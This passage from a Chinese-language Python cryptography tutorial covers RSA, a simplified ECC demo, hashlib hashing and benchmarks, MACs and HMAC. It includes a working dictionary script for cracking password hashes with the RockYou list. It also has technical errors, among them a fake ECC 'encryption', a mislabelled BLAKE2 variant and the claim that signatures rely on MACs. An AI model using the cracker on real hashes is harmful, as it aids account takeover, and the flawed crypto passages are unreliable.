# Encrypting the Message.
cipher_text = public_key.encrypt(
    text_to_encrypt,  # Message to be encrypted.
    padding.OAEP(
        mgf=padding.MGF1(algorithm=hashes.SHA256()),  # Mask generation function with SHA256 hash algorithm.
        algorithm=hashes.SHA256(),  # Hash algorithm for encryption.
        label=None  # Optional label for customization (set to None).
    )
)
```

公钥使用 [OAEP（最优非对称加密填充）](https://en.wikipedia.org/wiki/Optimal_Asymmetric_Encryption_Padding) 和 SHA256 作为哈希算法来加密消息。这是一种在加密过程中添加随机性的安全方法，使其更加安全。

接下来，我们实现使用接收方私钥解密消息的功能：

```python
# 解密消息。
decrypted_message = private_key.decrypt(
    cipher_text,  # 加密后的消息。
    padding.OAEP(
        mgf=padding.MGF1(algorithm=hashes.SHA256()),  # 加密时使用的掩码生成函数。
        algorithm=hashes.SHA256(),  # 加密时使用的哈希算法。
        label=None  # 可选标签（设置为 None，与加密时类似）。
    )
)
```

使用与加密时相同的填充和哈希算法，通过私钥解密加密消息。我们将在下一章更详细地了解哈希算法。

最后，我们打印执行结果，看看效果如何：

```python
# 以彩色显示信息。
print(f"{Fore.MAGENTA}原始消息: {text_to_encrypt}")  # 以洋红色打印原始消息。
print(f"{Fore.RED}加密消息: {cipher_text} ", cipher_text)  # 以红色显示加密消息。
print(f"{Fore.GREEN}解密消息: {decrypted_message.decode()}")  # 以绿色显示解密消息。
```

让我们运行它：

```
$ python asymmetric_cryptography.py
```

```
E:\repos\Cryptography-with-Python\CWP\Chapter-3>python asymmetric_cryptography.py
原始消息: b'Cryptography with Python'
加密消息: b'q\xa5\xbb|$\x93\x07\xaez!&\xb1\x03\x10<\x8a\r\x93S]\xd1T\xcfa\xc5g[\x16\xa6A\x89\x07[\x931\xd7P\xb63\xdf\x88u\xe5\xaf\xeFbO)\xc3v\x13\xe3\x91\x14\xcf\xf7F(\xd5B\x11$o\xc3\xc9\xd8s\xbdtF\xe0\xf04\x0cW$\xaej\xa2\x85\xc5\x84\xc9\x96\xa3C?\xac\xfd\xa2p\xf7\x15\xd1\x8b\xe9\x01\x98^^\x1e\xc7\xcd\xcb:-2\xfd\xaa\xb1\xc7)\xf9\xec\xeb\xc7\xae\xf2\x89\x96\x905\+\x7f\xef\xd9\xf2\x80\x1a\xe4\x08F\x94V\xd4\x8b&[M\xd9\x13\xf2]H\xe5\xb6\xed\x11\x92\x12\xc7\x0c\xed \xb3\xf5\r\xfbk!\xa8\xea\xb48\xebe\x84\xe9YP\xf7\x94\xe3f+)nfCo\xb2\x12\x1f\x91E\xd0+\xba\x8f\x8c\x89\x85y\x05\x052Zk\x04\x91\xa6\xbd\x95\xba\xa0\x01\xea\xa9\x5\xf5\xbb\xc4a\xf9\xb9Ug\xba\xf3\xad2\xb1\x9f\x1f\x17\xe6Ft7\xb0\xe3\x97\,\x80\xd5\xf7-Q'\xde\xe5\x93b\xc8B"  b'q\xa5\xbb|$\x93\x07\xaez!&\xb1\x03\x10<\x8a\r\x93S]\xd1T\xcfa\xc5g[\x16\xa6A\x89\x07[\x931\xd7P\xb63\xdf\x88u\xe5\xaf\xeFbO)\xc3v\x13\xe3\x91\x14\xcf\xf7F(\xd5B\x11$o\xc3\xc9\xd8s\xbdtF\xe0\xf04\x0cW$\xaej\xa2\x85\xc5\x84\xc9\x96\xa3C?\xac\xfd\xa2p\xf7\x15\xd1\x8b\xe9\x01\x98^^\x1e\xc7\xcd\xcb:-2\xfd\xaa\xb1\xc7)\xf9\xec\xeb\xc7\xae\xf2\x89\x96\x905\+\x7f\xef\xd9\xf2\x80\x1a\xe4\x08F\x94V\xd4\x8b&[M\xd9\x13\xf2]H\xe5\xb6\xed\x11\x92\x12\xc7\x0c\xed \xb3\xf5\r\xfbk!\xa8\xea\xb48\xebe\x84\xe9YP\xf7\x94\xe3f+)nfCo\xb2\x12\x1f\x91E\xd0+\xba\x8f\x8c\x89\x85y\x05\x052Zk\x04\x91\xa6\xbd\x95\xba\xa0\x01\xea\xa9\x5\xf5\xbb\xc4a\xf9\xb9Ug\xba\xf3\xad2\xb1\x9f\x1f\x17\xe6Ft7\xb0\xe3\x97\,\x80\xd5\xf7-Q'\xde\xe5\x93b\xc8B"
解密消息: Cryptography with Python

E:\repos\Cryptography-with-Python\CWP\Chapter-3>_
```

### 结论

太棒了！你已经成功使用 `cryptography` 库在 Python 中实现了 RSA。请注意，每次运行此程序时，都会生成一对新的密钥，因此接收方无法使用新生成的私钥来解密你使用上一次代码运行时的公钥加密的消息。

## 3.6 椭圆曲线密码学

椭圆曲线密码学（ECC）是一种公钥（非对称）密码学，它基于有限域上椭圆曲线的代数结构进行运算。这种方法以其能够以相对较小的密钥尺寸提供强大安全性而著称，使其成为传统非对称算法（如 RSA）的更优选择，尤其是在资源受限的环境中。

### ECC 的关键要素

- 1. **椭圆曲线的创新应用：** ECC 通过利用椭圆曲线的独特属性来区分自身。这些曲线由简单而优雅的数学方程定义，构成了 ECC 密码操作的支柱。在这些曲线上进行的交互和计算支撑了 ECC 中的加密和解密机制。
- 2. **更小密钥尺寸的高效性：** ECC 以更小的密钥尺寸提供与其他方法（如 RSA）相同级别的安全性。这种高效性使其非常适合移动设备和嵌入式系统等受限环境。
- 3. **安全强度：** 在椭圆曲线上求解离散对数问题的难度是 ECC 安全性的基石。这一数学挑战极其困难，使得 ECC 对暴力破解攻击和其他密码攻击具有极高的安全性。

### 加密和解密过程

- 1. **密钥对生成：** 与其他非对称加密类似，ECC 生成一个密钥对——一个公钥和一个私钥，它们通过椭圆曲线的属性和底层数学相互关联。
- 2. **公钥使用：** 公钥用于加密消息，确保只有相应私钥的持有者才能解密它们。
- 3. **私钥解密：** 私钥用于解密使用相应公钥加密的消息。这种非对称性确保了安全通信，因为私钥永远不需要被传输或泄露。

请注意，无论非对称密码学的类型如何，其基本概念都是相同的。它们都使用公钥和私钥。这些密钥是非对称密码学的基础。

## 3.7 在 Python 中实现椭圆曲线密码学

为了演示 ECC 的实际应用，我们现在将深入探讨一个 Python 示例。这种实践方法将巩固我们讨论过的概念，并让你真实地了解如何在软件中实现 ECC。

### 理解 Python 实现

在深入代码之前，让我们概述一下本节的目标。我们将：

- 1. **生成 ECC 密钥对：** 使用 ECC 创建一个私钥和一个公钥。
- 2. **公钥序列化：** 准备公钥以供传输或存储。
- 3. **加密和解密过程：** 利用 ECC 密钥对加密和解密消息。请注意，ECC 通常用于安全密钥交换而非直接数据加密，但为了简单起见，我们将在此使用它来演示基本概念。

### 编写代码

假设你已经安装了 `cryptography`，打开一个新的 Python 文件并编写以下内容：

```python
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives import hashes

# 生成 ECC 密钥对
private_key = ec.generate_private_key(ec.SECP384R1())
public_key = private_key.public_key()
# 序列化公钥以供共享/存储
pem_public_key = public_key.public_bytes(
    encoding=serialization.Encoding.PEM,
    format=serialization.PublicFormat.SubjectPublicKeyInfo
)
# 使用公钥加密消息（ECC 使用共享密钥进行加密）
shared_secret = private_key.exchange(ec.ECDH(), public_key)
derived_key = hashes.Hash(hashes.SHA256())
derived_key.update(shared_secret)
encrypted_message = derived_key.finalize()  # 简化的加密
```

```python
# 使用私钥解密消息（使用共享密钥）
decrypted_message = encrypted_message  # 简化的解密
print(f"公钥:\n{pem_public_key.decode('utf-8')}")
print(f"加密消息: {encrypted_message}")
print(f"解密消息: {decrypted_message}")
```

### 代码解释

让我们分解一下：

- 1. **密钥对生成：** 我们使用 `ec.generate_private_key()` 和 `SECP384R1()` 曲线来生成私钥。相应的公钥由此私钥派生。
- 2. **公钥序列化：** 公钥使用 `public_bytes()` 转换为 PEM 格式。这种序列化形式对于将公钥传输或存储到某处很有用。
- 3. **加密过程：** 由于 ECC 不直接加密数据，我们通过使用[椭圆曲线 Diffie-Hellman (ECDH)](https://example.com) 创建共享密钥并从中派生密钥来模拟加密。这个密钥（`encrypted_message`）代表我们的“加密”数据。
- 4. **解密过程：** 在真实场景中，接收方将使用其私钥重新创建共享密钥并解密消息。在这里，我们通过直接使用加密消息来简化它。

在 ECC 的背景下，解密过程与我们传统上了解的其他加密形式有微妙的不同：

- 1. **共享密钥创建：** 当发送方想要安全地传输数据时，他们使用接收方的公钥生成一个共享密钥。这是通过 ECDH 完成的。发送方拥有自己的私钥和接收方的公钥，它们组合在一起产生共享密钥。
- 2. **加密消息：** 然后使用共享密钥派生一个对称加密密钥。该密钥应用于实际消息，使用AES等对称加密算法对其进行加密。这一步的原因在于，ECC本身通常不直接用于加密大量数据，而是用于安全地交换密钥。

3.  **接收方解密：** 在接收方，他们使用自己的私钥和发送方的公钥来重新创建相同的共享密钥。这之所以可行，是由于椭圆曲线的数学特性。一旦他们拥有了这个密钥，就可以推导出与发送方相同的对称密钥，并解密消息。

运行代码：

```
$ python elliptic_curve.py
```

```
E:\repos\Cryptography-with-Python\CWP\Chapter-3>python elliptic_curve.py
Public Key:
-----BEGIN PUBLIC KEY-----
MHYwEAYHKoZIzj0CAQYFK4EEACIDYgAE8/Cy6qdzRa3afQKlUT1f1n+eMEg1h7Zz
upt3It/D79jFRw3c26eO3ibfXZwnwnZKjGitVZ/h0WqK0WRWnjUx2zgHpbpkbuT
84fyugeTnscIS5w3CPnKrQw+1in3pm6P
-----END PUBLIC KEY-----

Encrypted Message: b'\x0eP/&\xd6\xf9*\xfcB\x87\x11\x0f\x0cV\x0f\x8c\x18}\x06\x04\x00\xa11B\xb7\xb9\xb0\xe2\x86\xac\xe2U'
Decrypted Message: b'\x0eP/&\xd6\xf9*\xfcB\x87\x11\x0f\x0cV\x0f\x8c\x18}\x06\x04\x00\xa11B\xb7\xb9\xb0\xe2\x86\xac\xe2U'

E:\repos\Cryptography-with-Python\CWP\Chapter-3>
```

在我们上面的简化示例中，我们跳过了对称密钥生成和直接消息加密这些额外步骤。我们直接使用了`encrypted_message`，它代表了共享密钥和派生对称密钥过程的结果。这种简化是为了演示目的，使我们能够专注于ECC部分，而无需在代码中集成AES等对称加密算法所带来的额外复杂性。然而，在一个功能完善的应用程序中，这些额外步骤对于有效保护数据至关重要；顺便说一句，如果你想挑战自己，这是一个很棒的项目想法！

## 3.8 结论

至此，本章内容已结束。在本章中，我们学习了非对称密码学。我们了解了它与对称密码学的区别，并学习和实现了RSA、ECC的加密与解密。在下一章中，我们将学习密码学哈希函数；请做好准备！

# 第四章：密码学哈希函数

## 4.1 什么是密码学哈希函数

哈希函数是密码学算法，它将任意大小的输入数据转换为固定大小的字节字符串。输出被称为哈希值或哈希摘要，是输入数据的唯一表示，通常用于数据完整性验证和安全措施。

回到我们最喜欢的角色。假设Alice想安全地向Bob发送一个敏感文件。在发送之前，Alice使用哈希函数为该文件生成一个唯一的指纹。这个指纹，即哈希值，随文件一起发送给Bob。收到文件后，Bob独立计算接收到的文件的哈希值。如果他计算的哈希值与Alice发送的匹配，他就可以确信文件在传输过程中没有被篡改或损坏。如果哈希值不同，则表明可能存在篡改或数据损坏，Bob应在使用文件前进行调查。

### 核心特性

1.  **确定性输出**：相同的输入总是生成相同的哈希值。
2.  **固定输出大小**：无论输入大小如何，哈希函数都产生固定长度的输出。
3.  **不可逆性**：从哈希值推导出原始输入数据在计算上是不可行的。

### 在数据安全中的重要性

1.  **数据认证**：验证传输或存储数据的完整性。
2.  **数据机密性**：通过安全的密码存储和访问控制机制保护敏感信息。
3.  **消息认证码（MACs）**：构建MAC以确保消息完整性。

## 4.2 常见的哈希函数

哈希函数是密码学的基石，它将输入数据转换为固定长度的字节字符串。它们广泛应用于各种安全应用和协议中，包括SSL/TLS、SSH和数字签名。

### MD5（消息摘要算法5）

- 128位哈希值：MD5曾经是哈希函数的标准选择。然而，现在它被认为存在弱点且易受攻击，特别是碰撞攻击（两个不同的输入产生相同的哈希值）。这种漏洞破坏了算法的完整性，使其不再适合进一步的密码学用途。

### SHA（安全哈希算法）系列

1.  **SHA-1（160位）**：最初是一个流行的选择，SHA-1现在被认为存在漏洞。其抗碰撞性已被破坏，正如2017年创建两个产生相同哈希值（碰撞）的不同输入所证明的那样。因此，它不再被推荐用于安全关键型应用。
2.  **SHA-256和SHA-512**：作为SHA-2系列的一部分，这些算法分别提供256位和512位的哈希值。在SHA-1被发现漏洞之后，它们是目前最安全且使用最广泛的哈希函数。SHA-2对已知攻击方法仍然保持稳健，是各种安全应用的标准选择。
3.  **SHA-3**：作为公开竞赛的一部分开发，SHA-3不仅仅是SHA-2的增量更新，而是一种完全不同的方法，基于Keccak算法。它提供与SHA-2相同的哈希长度（224、256、384、512位），并增加了额外的安全特性。SHA-3被认为能够抵御许多密码学攻击，并作为SHA-2的备份，遵循密码学多样性的原则。

### BLAKE2

4.  **BLAKE2**：作为SHA-2和SHA-3的替代方案，BLAKE2在不牺牲安全性的情况下提供高速性能。它通常在性能关键型应用中更受青睐。BLAKE2b和BLAKE2s是两个主要变体，分别针对64位和32位平台进行了优化。

### RIPEMD-160

5.  **RIPEMD-160**：一个不太知名但仍然相关的算法，RIPEMD-160在输出大小方面与SHA-1相似，但内部结构不同。它有时与其他哈希函数一起用于区块链应用中以增加安全性。

### 理解差异

1.  **位长度**：在哈希函数的安全性中起着关键作用。通常，哈希值越长，哈希碰撞的概率就越低。例如，SHA-1的160位哈希值与SHA-256的256位哈希值和SHA-512的512位哈希值相比，安全性较低。
2.  **抗碰撞性**：SHA-2比SHA-1和MD5提供显著更强的抗碰撞性。这使得它们更适合于需要保持数据完整性的现代密码学应用。

## 4.3 密码学哈希函数的应用

哈希函数有多种应用。哈希函数的重要性怎么强调都不为过。其中一些应用包括：

### 数据完整性验证

正如我们之前所说，哈希函数用于验证文件的完整性。通过比较传输前后的哈希值，文件中的任何更改都会因哈希值不同而显而易见。

### 密码存储

哈希函数对密码进行哈希处理以实现安全存储。存储哈希后的密码而不是明文，可以防止在数据泄露时暴露。

### 数字签名

哈希函数有助于数字签名。消息的哈希值使用发送方的私钥进行加密，使其他人能够通过使用发送方的公钥解密哈希值来验证发送方的身份。

### 数据验证

哈希函数通过生成唯一的哈希值来认证数据，确保数据完整性并防止未经授权的修改。

### 取证分析

在取证调查中，哈希函数通过比较文件的哈希值来验证其完整性。文件的任何更改都可以通过其哈希值的变化来检测。

### 密码学安全

哈希函数在各种密码学协议中至关重要，确保安全的数据交换和完整性。

## 4.4 Python 中的哈希

通常，在理解了哈希函数的底层概念后，我们来看看如何在 Python 中实现它们。为此，我们将使用 Python 的 hashlib 库。hashlib 模块是 Python 的标准库，在 Python 安装中默认可用。它提供了处理各种哈希算法的功能，如 MD5、SHA-1、SHA-2、SHA-3、BLAKE2 等，允许用户计算哈希值以用于数据完整性验证、安全密码存储和其他密码学目的。由于它是标准库，我们不需要安装它，因为它已经可供我们使用。

### 探索 hashlib 模块

在本小节中，我们将使用 Python 内置的 hashlib 模块来使用不同的哈希算法。让我们开始吧：

```python
import hashlib

# 使用 UTF-8 编码将其编码为字节
message = "Some text to hash".encode()
```

我们将对这个消息字符串使用不同的哈希算法，从 MD5 开始：

```python
# 使用 MD5 进行哈希（不推荐）
print("MD5:", hashlib.md5(message).hexdigest())
```

输出：

```
MD5: 3eecc85e6440899b28a9ea6d8369f01c
```

MD5 现在已经相当过时，你不应该使用它，因为它不具备抗碰撞性。让我们试试 SHA-2：

```python
# 使用 SHA-2 进行哈希（SHA-256 和 SHA-512）
print("SHA-256:", hashlib.sha256(message).hexdigest())
print("SHA-512:", hashlib.sha512(message).hexdigest())
```

输出：

```
SHA-256: 7a86e0e93e6aa6cf49f19368ca7242e24640a988ac8e5508dfcede39fa53faa2
SHA-512: 96fa772f72678c85bbd5d23b66d51d50f8f9824a0aba0ded624ab61fe8b602bf4e3611075fe13595d3e74c63c59f7d79241acc97888e9a7a5c791159c85c3ccd
```

[SHA-2](https://en.wikipedia.org/wiki/SHA-2) 是一个包含 6 种哈希函数的家族：SHA-224、SHA-256、SHA-384、SHA-512、SHA-512/224 和 SHA-512/256。其中 SHA-256 和 SHA-512 是目前使用最广泛的。

如前所述，它被称为 SHA-2（安全哈希算法 2）是有原因的：它是 [SHA-1](https://en.wikipedia.org/wiki/SHA-1) 的后继者，而 SHA-1 已经过时且容易被破解。SHA-2 的动机是生成更长的哈希值，从而提供比 SHA-1 更高的安全级别。

尽管 SHA-2 至今仍在使用，但许多人认为对 SHA-2 的攻击只是时间问题；研究人员担心其长期安全性，因为它与 SHA-1 相似。

因此，[SHA-3](https://en.wikipedia.org/wiki/SHA-3) 被 [NIST](https://en.wikipedia.org/wiki/NIST) 作为备用方案引入，它是一种与 SHA-2 和 SHA-1 完全不同的[海绵函数](https://en.wikipedia.org/wiki/Sponge_function)。让我们在 Python 中看看它：

```python
# 使用 SHA-3 进行哈希
print("SHA-3-256:", hashlib.sha3_256(message).hexdigest())
print("SHA-3-512:", hashlib.sha3_512(message).hexdigest())
```

输出：

```
SHA-3-256: d7007c1cd52f8168f22fa25ef011a5b3644bcb437efa46de34761d3340187609
SHA-3-512: de6b4c8f7d4fd608987c123122bcc63081372d09b4bc14955bfc828335dec1246b5c6633c5b1c87d2ad2b777d713d7777819263e7ad675a3743bf2a35bc699d0
```

SHA-3 不太可能在短期内被破解。事实上，数百名熟练的密码分析家都未能破解 SHA-3。

我们所说的哈希算法中的“安全”是什么意思？哈希函数具有许多安全特性，包括[抗碰撞性](https://example.com)，这是由算法提供的，使得攻击者极难找到两个完全不同的消息产生相同的哈希值。

[原像抗性](https://example.com)也是哈希算法安全性的关键因素。具有原像抗性的算法使得攻击者在给定哈希值的情况下，难以且耗时地找到原始消息。

SHA-2 仍被认为是安全的，因此升级到 SHA-3 的动力有限。此外，由于 SHA-3 相比 SHA-2 并没有速度上的提升，切换的动力就更小了。

如果我们想使用一个比 SHA-2 更快、更安全，并且至少与 SHA-3 一样安全的哈希函数呢？答案在于 [BLAKE2](https://example.com)：

```python
# 使用 BLAKE2 进行哈希
# 256 位 BLAKE2（或 BLAKE2s）
print("BLAKE2c:", hashlib.blake2s(message).hexdigest())
# 512 位 BLAKE2（或 BLAKE2b）
print("BLAKE2b:", hashlib.blake2b(message).hexdigest())
```

输出：

```
BLAKE2c: 6889074426b5454d751547cd33ca4c64cd693f86ce69be5c951223f3af845786
BLAKE2b: 13e2ca8f6a282f27b2022dde683490b1085b3e16a98ee77b44b25bc84a0366afe8d70a4aa47dd10e064f1f772573513d64d56e5ef646fb935c040b32f67e5ab2
```

BLAKE2 哈希比 SHA-1、SHA-2、SHA-3 甚至 MD5 都要快。它比 SHA-2 更安全，并且适用于支持多核系统并行计算的现代 CPU。

它被广泛使用，并已集成到主要的密码学库中，如 [OpenSSL](https://example.com)、[Sodium](https://example.com) 等。在下一小节中，我们将对使用 `hashlib` 探索的这些不同哈希函数进行基准测试！

### 哈希函数基准测试

并非所有的哈希函数都是生而平等的。有些更快但安全性较低，而另一些可能更健壮但更慢。了解各种哈希函数的性能可能至关重要，尤其是在速度是应用程序中一个重要考虑因素时。

在本节中，我们将对 Python `hashlib` 库中可用的不同密码学哈希函数进行基准测试分析。我们将比较流行的算法，如 MD5、SHA-1、SHA-2、SHA-3 和 BLAKE2，测量它们在一百万次迭代中的执行时间。此练习将提供关于它们效率的见解，并帮助您在为需求选择合适的哈希函数时做出明智的选择。

让我们深入代码，看看这些算法如何相互比较：

```python
import timeit

hash_names = [
    'md5', 'sha1',
    'sha224', 'sha256', 'sha384', 'sha512',
    'sha3_224', 'sha3_256', 'sha3_384', 'sha3_512',
    'blake2b', 'blake2s',
]

for hash_name in hash_names:
    print(f"[*] Benchmarking {hash_name}...")
    setup = f"import hashlib; hash_fn = hashlib.{hash_name}"
    print(timeit.timeit('hash_fn(b"test").hexdigest()', setup=setup, number=1000000))
    print()
```

我们使用 Python 内置的 `timeit` 模块来执行每个哈希函数一百万次。以下是每个哈希函数所花费的时间：

```
[*] Benchmarking md5...
0.8403187
[*] Benchmarking sha1...
0.8758762
[*] Benchmarking sha224...
0.9750533
[*] Benchmarking sha256...
0.9619758
[*] Benchmarking sha384...
1.1415411
[*] Benchmarking sha512...
1.1292278
[*] Benchmarking sha3_224...
1.2976045
[*] Benchmarking sha3_256...
1.2962614
[*] Benchmarking sha3_384...
1.2897581
[*] Benchmarking sha3_512...
1.3254947
[*] Benchmarking blake2b...
0.5918193
[*] Benchmarking blake2s...
0.4935460
```

这是以秒为单位。如你所见，BLAKE-2 显然是这里的赢家。

### 破解哈希

在本小节中，我们将构建一个简单的 Python 脚本，演示使用 `hashlib` 库和字典文件通过暴力破解方法破解密码学哈希的过程。该技术尝试列表中的所有可能单词，以找到产生该哈希的原始输入。

首先，让我们安装 `tqdm` 库以显示进度条：

```bash
$ pip install tqdm
```

打开一个名为 `crack_hashes.py` 的新 Python 文件，并添加以下内容：

```python
import hashlib
from tqdm import tqdm

# 支持的哈希类型列表，完整列表请参见
# hashlib.algorithms_available
hash_names = [
    'blake2b', 'blake2s',
    'md5', 'sha1',
    'sha224', 'sha256', 'sha384', 'sha512',
    'sha3_224', 'sha3_256', 'sha3_384', 'sha3_512',
]
```

我们定义了一个 `hashlib` 支持的哈希算法列表。现在让我们创建破解函数：

```python
def crack_hash(hash, wordlist, hash_type=None):
    """使用字典文件破解哈希。

    Args:
        hash (str): 要破解的哈希值。
        wordlist (str): 字典文件的路径。

    Returns:
        str: 破解后的哈希值。"""
    hash_fn = getattr(hashlib, hash_type, None)
    if hash_fn is None or hash_type not in hash_names:
        # 不支持的哈希类型
        raise ValueError(f'[!] 无效的哈希类型: {hash_type}，支持的类型有 {hash_names}')

    # 计算字典文件中的行数以设置总数
    total_lines = sum(1 for line in open(wordlist, 'r'))
    print(f"[*] 正在使用 {hash_type} 和包含 {total_lines} 个单词的列表破解哈希 {hash}。")

    # 打开字典文件
    with open(wordlist, 'r') as f:
        # 遍历每一行
        for line in tqdm(f, desc='破解哈希', total=total_lines):
            if hash_fn(line.strip().encode()).hexdigest() == hash:
```

return line

上述函数接受三个参数：要破解的实际目标`hash`、`wordlist`文件名以及`hash_type`（是MD5、SHA-1、SHA256等）：

- 首先，我们验证目标`hash_type`是否被`hashlib`支持且在我们的列表中。如果支持，`hash_fn`将包含哈希函数。如果不支持，我们只需抛出一个`ValueError`，指示无效的哈希类型。
- 其次，我们对wordlist文件进行初步遍历以计算行数，然后将其设置在`total_lines`变量中，传递给`tqdm()`的`total`参数。
- 最后，我们打开`wordlist`文件，遍历它（通过包装`tqdm`来打印进度条），并对每一行进行哈希处理，将其与目标`hash`进行比较。如果相等，我们就返回该单词（这样我们就找到了密码）。

现在我们有了核心函数，让我们使用`argparse`来解析用户传递的命令行参数：

```
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description='Crack a hash using a wordlist.')
    parser.add_argument('hash', help='The hash to crack.')
    parser.add_argument('wordlist', help='The path to the wordlist.')
    parser.add_argument('--hash-type', help='The hash type to use.', default='md5')
    args = parser.parse_args()
    print()
    print("[+] Found password:", crack_hash(args.hash, args.wordlist, args.hash_type))
```

因此，`hash`和`wordlist`是必需参数，而`--hash-type`默认设置为MD5（如果未传递任何内容）。

在运行脚本之前，让我们编造一个目标哈希来破解。我在交互式Python shell中进行此操作：

```
>>> import hashlib
>>> hashlib.sha256(b"abc123")
<sha256 _hashlib.HASH object @ 0x00000123B881FF50>
>>> hashlib.sha256(b"abc123").hexdigest()
'6ca13d52ca70c883e0f0bb101e425a89e8624de51db2d2392593af6a84118090'
>>> exit()
```

哈希函数返回一个哈希对象，因此我们需要调用`hexdigest()`函数来获取其字符串形式。

我还使用了[RockYou词表](https://www.google.com/search?q=the+RockYou+wordlist)（约135MB），其中包含超过1400万个密码。我还把我虚构的`abc123`密码移到了文件末尾。你可以使用任何你想要的词表。

现在让我们运行脚本：

```
$ python crack_hashes.py
6ca13d52ca70c883e0f0bb101e425a89e8624de51db2d2392593af6a84118090
rockyou.txt --hash-type sha256
[*] Found password: abc123
```

### 结论

好了，我们完成了本章内容，其中我们对密码学哈希的世界以及如何对其进行暴力破解提供了简单而富有教育意义的见解。虽然这仅仅是触及皮毛，但它为理解哈希和安全原理提供了一个良好的起点。

# 第五章：消息认证与数字签名

## 5.1 消息认证码（MAC）

正如你所听到的（并且可能已经听腻了），在数字通信领域，数据的完整性和真实性至关重要。如果没有这些保障措施，消息可能会被拦截、篡改甚至伪造，导致严重后果。这就是消息认证码（MAC）发挥作用的地方。MAC是密码学工具，为验证传输数据的完整性和来源提供了强大的机制。

消息认证码（MAC），也称为认证标签，是使用密码算法和密钥生成的一小段数据。这个MAC被附加到消息上，形成一个安全的数据包，可以通过任何通信渠道传输。

### MAC的作用

MAC主要有两个目的：

1.  **数据完整性验证：** MAC确保消息在传输过程中未被篡改。对消息的任何修改都会导致不同的MAC，从而提醒接收者消息已被破坏。
2.  **来源认证：** MAC确认消息发送者的身份。只有发送者拥有生成正确MAC所需的密钥。如果未经授权的一方试图伪造消息，他们将无法生成有效的MAC，从而暴露其欺骗行为。

### MAC的生成与验证

MAC生成涉及将密码算法应用于消息和密钥。生成的MAC是一个固定长度的值，通常比原始消息短。

另一方面，MAC验证涉及使用相同的算法、接收到的消息和密钥重新计算MAC。如果重新计算的MAC与接收到的MAC匹配，则认为消息是真实且未被修改的。

### 常见的MAC算法

有几种MAC算法被广泛使用，每种都有其优点和局限性。一些最常见的算法包括：

1.  **HMAC（基于哈希的消息认证码）：** HMAC是一种广泛使用的多功能算法，它使用哈希函数和密钥来生成MAC。
2.  **CMAC（基于密码的消息认证码）：** CMAC使用分组密码来生成MAC，提供强大的安全性，但可能带来更高的计算开销。
3.  **GMAC（伽罗瓦/计数器模式消息认证码）：** GMAC是一种相对较新的算法，提供强大的安全性和性能，特别适用于高速网络。

### MAC的应用

MAC在各种安全应用中发挥着至关重要的作用，包括：

1.  **数字签名：** 数字签名依赖MAC来确保签名消息的完整性和真实性。
2.  **网络通信：** MAC通常用于保护网络流量免受未经授权的修改或重放攻击。
3.  **数据存储：** MAC可用于验证存储数据的完整性，防止未被发现的篡改。
4.  **软件更新：** MAC可用于认证软件更新，确保用户收到发布者提供的真实更新。

### 哈希与MAC

我知道你可能想知道MAC与密码学哈希（我们在上一章讨论过）有何不同。现实情况是，虽然哈希和消息认证码（MAC）在数据安全中都扮演着重要角色，但它们的目的不同，运作方式也不同。让我们看看它们的区别：

#### 目的

-   **哈希：** 哈希主要用于数据完整性验证。它们生成唯一的数字指纹，确保任何修改都会导致不同的哈希值。
-   **MAC：** MAC具有双重目的：数据完整性验证和来源认证。它们不仅确保数据未被篡改，还验证消息是否来自合法的发送者。

#### 密钥参与

-   **哈希：** 哈希不需要密钥。它们基于密码哈希函数，将输入数据转换为固定长度的输出。
-   **MAC：** MAC依赖于发送方和接收方共享的密钥。这个密钥被纳入MAC生成过程，防止未经授权的一方伪造有效的MAC。

#### 应用

-   **哈希：** 哈希广泛应用于软件分发、数字签名和文件完整性检查。它们确保下载的软件或文件是真实且未被修改的。
-   **MAC：** MAC通常用于网络通信、安全消息传递和数据存储。它们保护传输的消息免受未经授权的修改，并验证发送者的身份。

现在我们知道了什么是消息认证码（MAC）以及它们与密码学哈希的区别，让我们来谈谈最常见的MAC算法——HMAC（基于哈希的MAC）。

## 5.2 基于哈希的消息认证码（HMAC）

HMAC代表基于哈希的消息认证码，是一种特定类型的MAC，它将密码哈希函数与密钥相结合。这种组合为验证数据完整性和认证数字消息的来源提供了强大的手段。

HMAC的有效性在于其对哈希函数和密钥的双重利用。正如上一章所讨论的，哈希函数（如SHA-2）是单向操作，将消息转换为固定长度的、看似随机的字符串。添加密钥引入了标准哈希函数所不具备的安全级别。这种组合使HMAC成为密码学应用中的强大工具。

### HMAC的目的和意义

HMAC在保护数字通信中的数据完整性和真实性方面发挥着至关重要的作用。它提供了一个强大的机制来验证以下内容：

1.  **数据完整性：** HMAC显著降低了传输中数据被篡改的风险。与普通哈希不同，普通哈希可以被任何知道哈希函数的人计算，而HMAC需要知道密钥。这意味着消息的任何改动都会导致完全不同的HMAC值，攻击者若没有密钥则无法正确重新计算该值。

2. **来源认证**：通过引入仅发送方和预期接收方知晓的密钥，HMAC能有效验证消息来源。这在数据安全和发送方真实性至关重要的场景中尤为关键。

### HMAC的生成与验证流程

HMAC的生成与验证涉及两轮哈希计算过程：

- **密钥派生**：若密钥长度不符合要求，首先会进行填充以匹配哈希函数的块大小。填充通常通过将密钥与常量进行异或运算实现。随后，从填充后的密钥中派生出两个独立密钥——内层密钥和外层密钥。
- **HMAC计算**：消息被填充至哈希函数块大小的整数倍。接着，以内层密钥作为哈希函数的输入，对填充后的消息进行计算，生成中间哈希值。之后，以外层密钥与该中间哈希值共同作为输入，生成最终的HMAC。
- **HMAC验证**：接收方使用收到的消息、密钥和哈希函数重新计算HMAC。若重新计算的HMAC与收到的MAC匹配，则认为消息真实且未被修改。
- **HMAC算法变体**：HMAC中哈希函数的选择直接影响其安全性与性能。例如，SHA-256因其速度与安全性的平衡而常用，而SHA-512可能被用于需要更高安全性的场景，尽管计算效率可能有所降低。

### HMAC的优势

HMAC为数据安全提供了多项优势：

1. **强安全性**：基于密码学哈希函数和密钥，HMAC能有效抵御未授权修改和伪造。
2. **高效计算**：HMAC计算效率高，适用于实时应用和大规模数据传输。
3. **通用性**：HMAC可与多种哈希函数配合使用，支持不同的安全级别和消息尺寸。
4. **抗密码学攻击**：HMAC设计上能抵御已知的密码学攻击，包括碰撞攻击和原像攻击，使其成为安全关键应用的可靠选择。

### HMAC的应用

HMAC广泛应用于各类安全敏感场景，包括：

1. **网络通信**：在IPsec和TLS等协议中，HMAC保护网络流量免受未授权修改或重放攻击。
2. **数字签名**：HMAC确保数字签名消息的完整性和真实性。
